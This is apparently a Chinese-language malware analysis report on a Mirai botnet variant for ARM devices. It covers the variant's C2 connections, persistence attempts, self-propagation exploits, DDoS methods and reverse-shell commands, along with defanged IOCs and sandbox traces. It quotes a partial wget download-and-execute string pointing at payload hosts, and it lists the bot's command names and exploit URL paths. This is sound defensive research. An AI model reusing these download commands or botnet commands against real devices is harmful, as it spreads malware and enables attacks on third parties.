---
title: "恶意样本分析：Mirai（ELF · elf · 5cecb8ca）"
published: 2026-11-28
draft: false
description: "恶意（置信度中）：Mirai · botnet/dropper/backdoor · 难度 hard · 动态沙箱 + 静态反编译"
tags: ["Mirai","botnet","dropper","backdoor","ELF"]
listTitle: "Mirai · 5cecb8ca"
family: "Mirai"
behaviors: ["botnet","dropper","backdoor"]
formats: ["ELF"]
verdict: "恶意"
confidence: "中"
analysisMethod: "动态沙箱分析（Linux 样本）+ 静态反编译"
category: "恶意样本日报"
lang: "zh"
---

> [!WARNING]
> **判定：恶意** · 家族 **Mirai**（存疑） · 置信度 **中**
> 
> 别名：Mirai.swag、Swag、ELF Mirai variant
> 
> 32 位 ARM 静态 ELF 僵尸网络程序：内置 22 类 IoT/Telnet 漏洞自传播模块与 33 种 DDoS 攻击方法，明文 C2 指令支持远程 shell、载荷更新与进程清理；运行期反复连接硬编码 C2、枚举 /proc 进程名并探测 /etc/init.d 与 /etc/rc.local 持久化。恶意性质由反编译与运行期系统调用追踪共同证实。

## 速览

| 项目 | 内容 |
|:--|:--|
| 家族 | **Mirai** · 别名 Mirai.swag、Swag、ELF Mirai variant · _存疑_ |
| 置信度 | **中** |
| 行为类 | botnet · dropper · backdoor |
| 难度 | hard |
| 首次出现 | 2026-11-27 12:45:23 |
| 分析方法 | 动态沙箱分析（Linux 样本）+ 静态反编译 |
| 来源 | [MalwareBazaar](https://bazaar.abuse.ch/sample/5cecb8ca864cd613e25f8ee1b70d482c01a081252be2f99d8f3d1afaa877a52b/) |

## 攻击链

<svg viewBox="0 0 720 302" width="100%" role="img" aria-label="攻击链概览" xmlns="http://www.w3.org/2000/svg" style="font-family:inherit;font-size:13px;line-height:1.2">
<defs><marker id="acArrow" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse"><path d="M0,0 L10,5 L0,10 z" fill="currentColor" fill-opacity="0.55"/></marker></defs>
<line x1="26" y1="34" x2="26" y2="234" stroke="currentColor" stroke-opacity="0.22" stroke-width="2"/>
<circle cx="26" cy="34" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="34" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="39" fill="currentColor" font-weight="600" font-size="13.5">反复连接硬编码C2</text>
<text x="470" y="39" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1095</text>
<rect x="586" y="23" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="38" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">动态观测</text>
<circle cx="26" cy="84" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="84" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="89" fill="currentColor" font-weight="600" font-size="13.5">枚举/proc进程名</text>
<text x="470" y="89" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1057</text>
<rect x="586" y="73" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="88" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">动态观测</text>
<circle cx="26" cy="134" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="134" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="139" fill="currentColor" font-weight="600" font-size="13.5">探测init.d与rc.local</text>
<text x="470" y="139" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1037.004</text>
<rect x="586" y="123" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="138" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">动态观测</text>
<circle cx="26" cy="184" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="189" fill="currentColor" font-weight="600" font-size="13.5">冒充kworker内核线程</text>
<text x="470" y="189" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1036.005</text>
<text x="613" y="188" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">静态</text>
<circle cx="26" cy="234" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="239" fill="currentColor" font-weight="600" font-size="13.5">关闭看门狗保活</text>
<text x="470" y="239" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1562.001</text>
<text x="613" y="238" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">静态</text>
</svg>

## 样本标识

| 项目 | 值 |
|:--|:--|
| SHA-256 | `5cecb8ca864cd613e25f8ee1b70d482c01a081252be2f99d8f3d1afaa877a52b` |
| MD5 | _未记录_ |
| 大小 | 1,255,128 字节（1.2 MB） |
| 类型 | ELF · `elf` |

## 行为分析

共 **12** 条行为，每条都挂了证据；其中 **9** 条静态可得、**3** 条经动态分析取得。

### 1. 反复连接硬编码C2

`T1095` · 置信度 **高** · 动态

启动后反复以明文 TCP 连接 77[.]239[.]124[.]181:9050，连接失败后循环重试；隔离网络中内核返回 ENETUNREACH，未建立指令会话。

> **证据**：系统调用追踪：socket(AF_INET,SOCK_STREAM) -> connect({sin_port=htons(9050), sin_addr=77.239.124[.]181}) = -1 ENETUNREACH（连续十余次）；字符串 77.239.124[.]181:9052 亦出现在载荷下载 URL 中（off 993940）。
> 
> **来源**：`ref:30dc6ec4a6` · `ref:ea154189f7` · `ref:15a2152f1c`

### 2. 枚举/proc进程名

`T1057` · 置信度 **高** · 动态

遍历 /proc 下各 PID 的 comm 文件读取进程名，用于发现并清理同族或竞争进程，属于僵尸网络自我保护。

> **证据**：系统调用追踪：openat("/proc")、反复 openat/read "/proc/<pid>/comm"（读到 init(隔离环境)、sh、sleep、detonate 等）；字符串 /proc/%s/comm @ off 989280、/proc/%d/exe @ off 989300。
> 
> **来源**：`ref:30dc6ec4a6` · `ref:ea154189f7`

### 3. 探测init.d与rc.local

`T1037.004` · 置信度 **高** · 动态

尝试向 /etc/init.d 写入自启脚本并检查 /etc/rc.local，实现重启后的持久化；非 root 环境下写权限被拒。

> **证据**：系统调用追踪：access("/etc/init.d", W_OK) = -1 EACCES、access(".../etc/rc.local", F_OK) = -1 ENOENT；字符串 /etc/init.d/xs.main @ off 989328、/etc/rc.local @ off 989368、#!/bin/sh @ off 989348。
> 
> **来源**：`ref:30dc6ec4a6` · `ref:ea154189f7`

### 4. 冒充kworker内核线程

`T1036.005` · 置信度 **高** · 静态

将自身进程名改为 [kworker/0:<n>] 形式，伪装成 Linux 内核工作线程以躲避人工排查。

> **证据**：字符串 "[kworker/0:%d]" @ off 989392；同段相邻有 /proc/self/exe @ off 989264 与 /proc/%s/comm。
> 
> **来源**：`ref:ea154189f7` · `ref:e4aaa38018`

### 5. 关闭看门狗保活

`T1562.001` · 置信度 **中** · 静态

定位并终止系统 watchdog 守护进程、操作 /dev/watchdog 设备，防止设备重启导致样本退出，从而长期驻留。

> **证据**：字符串 /dev/watchdog、/dev/watchdog0、/dev/watchdog1、/dev/misc/watchdog、/bin/sw_watchdog、/usr/sbin/watchdog、/usr/bin/watchdogd。
> 
> **来源**：`ref:15a2152f1c` · `ref:3c8506252c`

### 6. 漏洞扫描自传播

`T1190` · 置信度 **高** · 静态

内置 22 类 Telnet/SSH 与 IoT Web 漏洞利用（realtek、hikvision、goahead、mikrotik、netgear、D-Link HNAP、Shellshock、UPnP 等），成功后下载并执行同族载荷。

> **证据**：命令表条目 !selfrep telnet/telnet23/telnetmulti/ssh22/http/rtsp/adb/mikrotik/hikvision/goahead/multiport/webcve/shellshock/smb/upnp/rdp/mysql/subnet/realtek；利用串 /cgi-bin/luci、/goform/setUsbUnload、/setup.cgi?todo=syscmd、/hedwig.cgi 等。
> 
> **来源**：`ref:ea154189f7` · `ref:12e9ddef6b` · `ref:0c65277877` · `ref:c539f4ae4e`

### 7. 下发33种DDoS攻击

`T1498` · 置信度 **高** · 静态

解析 C2 文本指令并启动对应洪泛线程，覆盖 SYN/ACK/SYNACK、UDP/UDP-raw/udpplain、TCP-raw、HTTP/HTTPS/TLS、HTTP/2、ICMP/GRE 等攻击类型。

> **证据**：字符串 synack/udp-raw/udpplain/tcp-raw/sslflood/h2flood/xmas/psh/vse/ovh/slow 等；攻击线程实现位于 rva 0x139f4（创建原始套接字、构造随机报文并循环发送）。
> 
> **来源**：`ref:0c65277877` · `ref:c539f4ae4e` · `ref:04542c1692`

### 8. 滥用Discord接口洪泛

`T1498.001` · 置信度 **高** · 静态

提供 discord 攻击方法：使用伪造的 Bot 令牌请求 /api/v9 各端点（gateway、channels、webhooks、invites 等），以 API 限流与带宽消耗方式实施攻击。

> **证据**：字符串 /api/v9/gateway @ off 990196、/api/v9/webhooks @ off 990268、Authorization: Bot %08x.%s @ off 989541、X-RateLimit-Bucket: %08x；命令表中 discord 与 flood 类方法同列。
> 
> **来源**：`ref:ea154189f7` · `ref:3c8506252c` · `ref:c539f4ae4e`

### 9. 远程命令与反弹Shell

`T1059.004` · 置信度 **高** · 静态

实现 !shellcmd 执行任意 shell 命令并回传输出、!openshell 建立交互式 shell，使受控设备成为可远程操控的后门节点。

> **证据**：字符串 !openshell @ off 995892、!shellcmd @ off 995904、"%s 2>&1"（命令输出重定向）；命令分派表位于 rva 0x1400 区域。
> 
> **来源**：`ref:ea154189f7` · `ref:0c65277877` · `ref:c539f4ae4e`

### 10. 下载并执行同族载荷

`T1105` · 置信度 **高** · 静态

自传播成功后通过 wget/curl 从 79[.]132[.]141[.]139:9052 或 77[.]239[.]124[.]181:9052 下载 swag.mips/mipsel/armv7l 到 /tmp 并 chmod 777 执行，按设备架构选择变种。

> **证据**：字符串 cd /tmp;wget hxxp://%s/swag.mipsel -O m ...、79.132.141[.]139:9052 @ off 1000227、下载目录 /tmp；利用串中固定 hxxp://79.132.141[.]139:9052/swag.mips。
> 
> **来源**：`ref:ea154189f7` · `ref:12e9ddef6b` · `ref:0c65277877`

### 11. 自删除运行文件

`T1070.004` · 置信度 **中** · 静态

通过 /proc/self/exe 定位并删除磁盘上的自身文件，仅保留内存映像，增加取证与静态提取难度。

> **证据**：字符串 /proc/self/exe @ off 989264、/proc/%d/exe @ off 989300、/proc/self/cmdline @ off 999620；进程运行期持续驻留且不退出（隔离执行超时被终止）。
> 
> **来源**：`ref:ea154189f7` · `ref:c4a1e9aa43`

### 12. 明文心跳与远程更新

`T1071` · 置信度 **高** · 静态

使用明文 ping/pong 心跳维持会话，支持 !update 下载替换自身、!kill 停止攻击任务，并解析 host=/port=/conns=/usleep= 等攻击参数。

> **证据**：字符串 ping、"pong %s"、!update @ off 995920、!kill @ off 995848；分派表含 host=/port=/conns=/usleep=/httpmode= 等参数键。
> 
> **来源**：`ref:ea154189f7` · `ref:0c65277877` · `ref:c539f4ae4e`


## IOC（已去武器化）

### 网络

:::caution
**待动态验证**：上述地址为静态分析所得，分析环境网络隔离下未观察到成功的连接或会话，真实 C2 的响应与下发内容仍未知。
:::

| 类型 | 值 | 端口 | 角色 | 证据来源 | 动态观测 |
|:--|:--|--:|:--|:--|:--|
| tcp | `77[.]239[.]124[.]181` | 9050 | c2 | 静态 | ⏳ 未观测 |
| http | `hxxp://79[.]132[.]141[.]139:9052/swag.mips` | 9052 | download | 静态 | ⏳ 未观测 |
| http | `hxxp://77[.]239[.]124[.]181:9052/swag[.]mips` | 9052 | download | 静态 | ⏳ 未观测 |

### 主机

**落地路径**

- `/etc/init.d/xs.main`
- `/etc/rc.local`
- `/tmp/m`
- `/tmp/x`
- `/tmp/telnet.sh`
- `/bin/sw_watchdog`
- `/dev/watchdog`
- `/dev/watchdog0`
- `/dev/watchdog1`

### 配置

| 键 | 值 | 必需 | 证据来源 |
|:--|:--|:--|:--|
| `c2_hosts` | `77[.]239[.]124[.]181` | 是 | 静态 |
| `c2_port` | `9050` | 是 | 静态 |
| `payload_hosts` | `79[.]132[.]141[.]139:9052, 77[.]239[.]124[.]181:9052` | 是 | 静态 |
| `encryption_algo` | `none(明文文本协议)` | 否 | 静态 |
| `protocol` | `明文 ping / pong %s 心跳 + 空格分隔指令` | 否 | 静态 |
| `c2_commands` | `!shellcmd,!openshell,!update,!kill,!selfrep <module>` | 否 | 静态 |
| `persist_path` | `/etc/init.d/xs.main` | 否 | 静态 |
| `arch_tag` | `armv7l` | 否 | 静态 |

## 不应误判

:::important
以下结论**容易被误判**，引用本报告时请注意。

- 不得仅凭 Discord API 相关字符串判定为窃密木马或账号窃取器：discord 属于内置 DDoS 攻击方法之一，用于滥用 API 限流与带宽，未发现凭据窃取逻辑。
- 不得因样本包含 MD5/SHA-1/SHA-256 常量就判定为勒索软件或加密器：这些常量来自静态链接的基础密码库，未发现文件加密行为。
- 不得声称已成功外联或建立 C2 会话：网络隔离环境下所有 connect 均返回 ENETUNREACH，未观测到任何指令流量。
- 不得声称持久化文件已成功写入：非 root 权限下 /etc/init.d 写入被拒，仅观测到探测与尝试。
- 不得将其当作 Windows PE 程序分析：样本为 32 位 ARM EABI5 静态 ELF。
:::

## 分析方法与局限

| 项目 | 内容 |
|:--|:--|
| 分析方法 | 动态沙箱分析（Linux 样本）+ 静态反编译 |
| 脱壳 | 否 |

**局限与待验证**

1. 网络隔离使 C2 会话无法建立：仅捕获到对 77[.]239[.]124[.]181:9050 的重复 connect 尝试（ENETUNREACH），未取得指令与心跳的真实报文。
2. 非 root 运行，/etc/init.d 写权限被拒、/etc/rc.local 不存在，持久化落地文件未能观测。
3. 载荷 swag.mips/swag.mipsel/swag.armv7l 因无网未下载，第二阶段内容与丢包链未知。
4. 运行期在超时阈值内未自行退出，部分延迟触发的自传播或攻击线程可能未被覆盖。
5. 僵尸网络分支命名缺乏厂商多引擎或 YARA 佐证，家族细分名称存在不确定性。

## 证据索引

<details>
<summary>展开 6 条工具证据</summary>

| 证据 ID | 工具 | 摘要 |
|:--|:--|:--|
| `ev-000001` | 字符串提取 | 字符串抽取（ascii 3946 条）及命令/路径/URL 线索 |
| `ev-000003` | 密码学常量识别 | MD5/SHA-1/SHA-256 常量命中，属静态链接密码库 |
| `ev-000007` | decompile.ghidra | entry @ 0x13020 反编译，确认 glibc 启动流程 |
| `ev-000008` | decompile.ghidra | FUN_000139f4 @ 0x139f4：原始套接字创建与报文循环（DDoS 线程） |
| `ev-000010` | dyn.trace.strace | 隔离执行系统调用追踪：C2 connect 尝试、/proc 枚举、持久化探测 |
| `ev-000050` | emu.qemu | 跨架构用户态执行，持续运行至超时（exit 137），无标准输出 |

</details>

---

_本报告样本不公开，IOC 已去武器化，仅供安全研究。_
